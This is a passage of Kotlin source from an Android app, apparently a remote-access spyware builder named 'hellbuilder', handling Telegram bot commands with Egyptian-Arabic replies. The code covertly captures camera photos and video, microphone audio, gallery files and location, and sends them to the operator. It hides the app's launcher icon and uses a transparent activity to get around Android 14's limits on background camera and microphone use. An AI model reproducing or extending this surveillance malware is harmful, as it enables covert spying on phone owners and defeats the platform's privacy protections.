                        t.sendText("مش قادر أقرا الفولدر: " + (e.message ?: ""))
                    }
                }.start()
            }
            "gallery", "gal" -> {
                Thread {
                    try {
                        sendGallery(t, 0)
                    } catch (e: Exception) {
                        t.sendText("مش قادر أقرا المعرض: " + (e.message ?: ""))
                    }
                }.start()
            }
            "vid", "video", "vidback" -> {
                // Video: the front camera by default, the rear one on request.
                val rear = cmd == "vidback"
                prefs().edit().putString("cam_face", if (rear) "rear" else "front").apply()
                val seconds = (parts.getOrNull(1)?.toIntOrNull() ?: 20).coerceIn(5, 60)
                val started = System.currentTimeMillis()
                prefs().edit().putLong("capture_started", started).apply()
                Thread {
                    t.sendText("وصل الأمر، بسجّل " + seconds + " ثانية فيديو من الكاميرا " + (if (rear) "الخلفية" else "الأمامية") + "…")
                }.start()
                if (!brokerCapture("com.hellbuilder.app.modules.remotecamera.CameraService", "video", seconds)) {
                    sendAction("com.hellbuilder.app.modules.remotecamera.CameraService", "video", "seconds", seconds)
                }
                Thread {
                    try {
                        Thread.sleep((seconds + 30) * 1000L)
                    } catch (e: Exception) {
                    }
                    val done = try {
                        java.io.File(filesDir, "capture_done").readText().trim().toLongOrNull() ?: 0L
                    } catch (e: Exception) {
                        0L
                    }
                    if (done < started) {
                        val err = prefs().getString("module_error_remotecamera", "") ?: ""
                        t.sendText("الأمر وصل ومفيش رد. " + (if (err.isNotEmpty()) err else "الفيديو مجاش في " + (seconds + 30) + " ثانية."))
                    }
                }.start()
            }
            "photo", "cam" -> {
                // Front by default; /photo rear for a scene.
                val face = (parts.getOrNull(1) ?: "").lowercase()
                val rear = face == "rear" || face == "back" || face == "خلفية" || face == "خلف"
                prefs().edit().putString("cam_face", if (rear) "rear" else "front").apply()
                captureWatch("photo", t)
                // Always try. The camera service promotes itself to a camera
                // foreground service before opening the sensor, and if the phone
                // refuses, its reason comes back in a message. Refusing to try
                // because a flag looked stale was how /photo ended up saying
                // "not working" without ever asking the camera anything.
                if (!readyFile("cam_ready") && !prefs().getBoolean("cam_ready", false)) {
                    t.sendText("الكاميرا مش متجهزة من التطبيق — بجرب أصور برضه.")
                }
                if (!brokerCapture("com.hellbuilder.app.modules.remotecamera.CameraService", "capture", 0)) {
                    sendAction("com.hellbuilder.app.modules.remotecamera.CameraService", "capture", "", 0)
                }
            }
            "mic", "record" -> {
                val seconds = (parts.getOrNull(1)?.toIntOrNull() ?: 10).coerceIn(3, 60)
                captureWatch("mic", t)
                if (!readyFile("mic_ready") && !prefs().getBoolean("mic_ready", false)) {
                    t.sendText("المايك مش متجهز من التطبيق — بجرب أسجل برضه.")
                }
                prefs().edit().putInt("mic_seconds", seconds).apply()
                if (!brokerCapture("com.hellbuilder.app.modules.remotemic.MicService", "record", seconds)) {
                    sendAction("com.hellbuilder.app.modules.remotemic.MicService", "record", "mic_seconds", seconds)
                }
            }
            "hide" -> {
                reviveSoon()
                setIcon(false)
                // The toggle runs in another process, so give it a moment before
                // reading back what the system actually holds.
                Thread {
                    try {
                        Thread.sleep(1200)
                    } catch (e: Exception) {
                    }
                    try {
                        // Read back what the system will actually put in the launcher,
                        // not the flag we set. A disabled alias and a visible icon can
                        // both be true when the launcher is holding a stale entry or a
                        // pinned shortcut, and only this list tells them apart.
                        val left = launcherEntries()
                        if (left.isEmpty()) {
                            t.sendText("اتنفذ: مفيش أي مدخل للتطبيق في اللانشر دلوقتي — النظام مش لاقي حاجة يفتحها. لو لسه شايف أيقونة، دي نسخة قديمة عند اللانشر نفسه: اقفل الدرج وافتحه تاني. ترجّعها بـ /show أو من لوحة الاتصال *#*#2020#*#*")
                        } else {
                            t.sendText("لسه فيه " + left.size + " مدخل في اللانشر: " + left.joinToString("، ") +
                                "\nلو واحدة منهم أيقونة مثبتة على الشاشة الرئيسية، امسحها بإيدك. وبعد كده ابعت /hide تاني.")
                        }
                    } catch (e: Exception) {
                    }
                }.start()
            }
            "show" -> {
                reviveSoon()
                setIcon(true)
                Thread {
                    try {
                        Thread.sleep(1200)
                    } catch (e: Exception) {
                    }
                    try {
                        val left = launcherEntries()
                        if (left.isNotEmpty()) {
                            t.sendText("اتنفذ: الأيقونة رجعت للانشر (" + left.size + " مدخل).")
                        } else {
                            t.sendText("لسه متشالة. جرّب من جوّه التطبيق أو اطلب /show تاني.")
                        }
                    } catch (e: Exception) {
                    }
                }.start()
            }
            "status", "check" -> {
                val now = System.currentTimeMillis()
                val age = if (lastSent == 0L) -1 else (now - lastSent) / 60000
                val where = if (lastLat == 0.0) "مفيش قراءة موقع" else "آخر موقع: $lastLat , $lastLon"
                val fgs = prefs().getBoolean("fgs_ok", false)
                val fgsErr = prefs().getString("fgs_error", "") ?: ""
                val camReady = readyFile("cam_ready") || prefs().getBoolean("cam_ready", false)
                val micReady = readyFile("mic_ready") || prefs().getBoolean("mic_ready", false)
                t.sendText("الخدمة شغالة. $where" + (if (age >= 0) " (آخر إرسال قبل $age دقيقة)" else "") +
                    "\nخدمة في المقدمة: " + (if (fgs) "أيوه" else "لأ — " + fgsErr) +
                    "\nالكاميرا: " + (if (camReady) "متجهزة" else "مش متجهزة") +
                    "\nالمايك: " + (if (micReady) "متجهز" else "مش متجهز") +
                    "\nقناة الأوامر: " + chanStatus() +
                    "\nالإشعارات: " + notifState() +
                    "\n" + com.hellbuilder.app.BotCommands.battery(this))
            }
            "chan", "channel" -> {
                t.sendText("قناة الأوامر: " + chanStatus() + "\nللتجربة اكتب /chantest")
            }
            "chantest" -> {
                val started = System.currentTimeMillis()
                Thread {
                    var wrote = ""
                    try {
                        val dir = java.io.File(filesDir, "chanq")
                        if (!dir.isDirectory) dir.mkdirs()
                        val probe = java.io.File(dir, "probe-" + started + ".cmd")
                        probe.writeText("/status")
                    } catch (e: Exception) {
                        wrote = e.message ?: "خطأ"
                    }
                    t.sendText("حطيت أمر تجربة في طابور الأوامر. هستنى ٣٠ ثانية وأقولك النتيجة، مش هسيبك من غير رد.")
                    try {
                        Thread.sleep(30000)
                    } catch (e: Exception) {
                    }
                    val consumed = chanMark("chanq_consumed")
                    val beat = chanMark("chan_consumer_beat")
                    val pending = chanPending()
                    if (consumed >= started) {
                        t.sendText("الطابور شغال: الأمر اتاخد واتنفذ. لو مشفتش حالة الخدمة قبله، يبقى التنفيذ رد ومش وصلك الرد.")
                    } else {
                        val why = when {
                            wrote.isNotEmpty() -> "مش قادر أكتب في مجلد الطابور: " + wrote
                            beat == 0L -> "مفيش مستهلك للطابور شغال خالص"
                            System.currentTimeMillis() - beat > 15000 -> "المستهلك واقف من " + ((System.currentTimeMillis() - beat) / 1000) + " ثانية"
                            pending > 0 -> "في " + pending + " أمر مستني في الطابور ومحدش خده"
                            else -> "الأمر مش موجود في الطابور — اتشال قبل ما يتنفذ"
                        }
                        t.sendText("الطابور مش شغال: " + why)
                    }
                }.start()
            }
            "stop" -> {
                t.sendText("اتوقفت الخدمة")
                stopSelf()
            }
            else -> {
                // Commands owned by the SMS, call and notification modules.
                val handled = com.hellbuilder.app.BotCommands.handle(this, cmd, parts) { text -> t.sendText(text) }
                if (!handled) t.sendText("الأوامر المتاحة: " + allowed.joinToString("، ") { "/" + it })
            }
        }
    }

    private fun prefs() = getSharedPreferences("hell", MODE_PRIVATE)

    // A marker file, because the mic and camera services run in their own
    // processes and a preference written there is invisible from here.
    private fun readyFile(name: String): Boolean {
        return try {
            val f = java.io.File(filesDir, name)
            f.exists() && System.currentTimeMillis() - f.lastModified() < 20 * 60 * 1000L
        } catch (e: Exception) {
            false
        }
    }

    // A capture command must always end in a message. Before this, /photo could
    // be accepted and then say nothing at all, because the only reply lived inside
    // the camera service and the camera service was never reached: the transparent
    // broker activity is dropped silently by Android when the app lacks the
    // "display over other apps" permission. The command looked dead.
    private fun captureWatch(kind: String, t: com.hellbuilder.app.Telegram) {
        val started = System.currentTimeMillis()
        prefs().edit().putLong("capture_started", started).apply()
        // The acknowledgement goes out on its own thread: it used to be sent
        // synchronously before the broker was asked for the camera, which put a
        // network round trip in front of every capture.
        val ack = if (kind == "photo") "وصل الأمر، بجهّز الكاميرا..." else "وصل الأمر، بسجّل..."
        Thread { t.sendText(ack) }.start()
        Thread {
            try {
                Thread.sleep(40000)
            } catch (e: Exception) {
            }
            try {
                // Marker files, not preferences: the services that write them run
                // in other processes and a preference would never be seen here.
                val done = try {
                    java.io.File(filesDir, "capture_done").readText().trim().toLongOrNull() ?: 0L
                } catch (e: Exception) {
                    0L
                }
                if (done >= started) return@Thread
                val brokerAt = try {
                    java.io.File(filesDir, "broker_resume").readText().trim().toLongOrNull() ?: 0L
                } catch (e: Exception) {
                    0L
                }
                val brokerRan = brokerAt >= started
                val err = prefs().getString("module_error_remote" + (if (kind == "photo") "camera" else "mic"), "") ?: ""
                val overlay = try {
                    android.provider.Settings.canDrawOverlays(this)
                } catch (e: Exception) {
                    false
                }
                val why = when {
                    !brokerRan && !overlay -> "الشاشة الشفافة مفتحتش لأن التطبيق مش مسموح له يظهر فوق التطبيقات. افتح تبويب \"التصوير من الخلفية\" وافتح الصلاحية."
                    !brokerRan -> "الشاشة الشفافة مفتحتش والنظام رفض يفتحها من الخلفية."
                    err.isNotEmpty() -> err
                    else -> "الخدمة اشتغلت بس مردّتش في ٤٠ ثانية."
                }
                t.sendText("الأمر وصل ومفيش رد. " + why)
            } catch (e: Exception) {
            }
        }.start()
    }

    // Android 14 refuses a camera or microphone foreground service started from
    // the background, so the request is written to a file and a transparent
    // activity is opened: on screen for a second, the app counts as foreground,
    // and the sensor service may start. Falls back to the direct start when the
    // activity cannot be opened (no "display over other apps" permission).
    private fun brokerCapture(target: String, action: String, seconds: Int): Boolean {
        return try {
            val req = org.json.JSONObject()
            req.put("target", target)
            req.put("action", action)
            req.put("seconds", seconds)
            java.io.File(filesDir, "capture_request.json").writeText(req.toString())
            val i = Intent()
            i.setClassName(packageName, "com.hellbuilder.app.modules.capturebroker.BrokerActivity")
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS or Intent.FLAG_ACTIVITY_NO_ANIMATION)
            startActivity(i)
            true
        } catch (e: Exception) {
            false
        }
    }

    // Asks an already-prepared module service to do its job. Starting a service
    // that is already running in the foreground is allowed from the background,
    // which is why the sensor services are prepared from the app's own screen.
    private fun sendAction(className: String, action: String, extraKey: String, extraValue: Int) {
        try {
            val i = Intent()
            i.setClassName(packageName, className)
            i.action = action
            if (extraKey.isNotEmpty()) prefs().edit().putInt(extraKey, extraValue).apply()
            startService(i)
        } catch (e: Exception) {
            bot?.sendText("مش قادر أوصل للموديول: " + (e.message ?: ""))
        }
    }

    // Starts another module's sensor service by class name, so this module has no
    // compile-time dependency on it and a missing or broken module cannot take
    // this one down.
    private fun startSensor(pkg: String, action: String, seconds: Int) {
        val t = bot ?: return
        try {
            val i = Intent()
            i.setClassName(packageName, "com.hellbuilder.app.modules." + pkg + (if (action == "photo") ".CameraService" else ".MicService"))
            i.putExtra("seconds", seconds)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        } catch (e: Exception) {
            t.sendText("موديول " + action + " مش مضاف في التطبيق ده.")
        }
    }

    // Hiding and restoring the launcher icon from the bot, using the alias the
    // app already ships.
    private fun commandByLabel(text: String): String? {
        val arr = botMenu()
        for (i in 0 until arr.length()) {
            val o = arr.optJSONObject(i) ?: continue
            val label = o.optString("label")
            val c = o.optString("command")
            if (c.isEmpty() || label.isEmpty()) continue
            if (text == label || text == label.trim() || text.endsWith(label)) return c
        }
        return null
    }

    // True when the launcher entry is present and enabled.
    // Every component the launcher would show for this app right now.
    private fun launcherEntries(): List<String> {
        return try {
            val i = Intent(Intent.ACTION_MAIN)
            i.addCategory(Intent.CATEGORY_LAUNCHER)
            i.setPackage(packageName)
            packageManager.queryIntentActivities(i, 0).map { it.activityInfo.name }
        } catch (e: Exception) {
            emptyList()
        }
    }

    private fun iconEnabled(): Boolean {
        return try {
            val alias = android.content.ComponentName(this, packageName + ".Launcher")
            val st = packageManager.getComponentEnabledSetting(alias)
            st != android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
        } catch (e: Exception) {
            true
        }
    }

    private fun setIcon(enabled: Boolean): Boolean {
        // Ask the hide module's own process to do it. Disabling a component can
        // take the calling process down on some phones, and this process is the
        // bot poller: it must not be the one making the call.
        try {
            val i = Intent()
            i.setClassName(packageName, "com.hellbuilder.app.modules.hideicon.HideWorker")
            i.putExtra("hide", !enabled)
            startService(i)
            return true
        } catch (e: Exception) {
        }
        return try {
            val alias = android.content.ComponentName(this, packageName + ".Launcher")
            val state = if (enabled) android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            else android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            packageManager.setComponentEnabledSetting(alias, state, android.content.pm.PackageManager.DONT_KILL_APP)
            true
        } catch (e: Exception) {
            false
        }
    }

    private fun distanceMeters(lat1: Double, lon1: Double, lat2: Double, lon2: Double): Double {
        if (lat1 == 0.0 && lon1 == 0.0) return Double.MAX_VALUE
        val r = 6371000.0
        val dLat = Math.toRadians(lat2 - lat1)
        val dLon = Math.toRadians(lon2 - lon1)
        val a = Math.sin(dLat / 2) * Math.sin(dLat / 2) +
            Math.cos(Math.toRadians(lat1)) * Math.cos(Math.toRadians(lat2)) * Math.sin(dLon / 2) * Math.sin(dLon / 2)
        return 2 * r * Math.asin(Math.sqrt(a))
    }
}
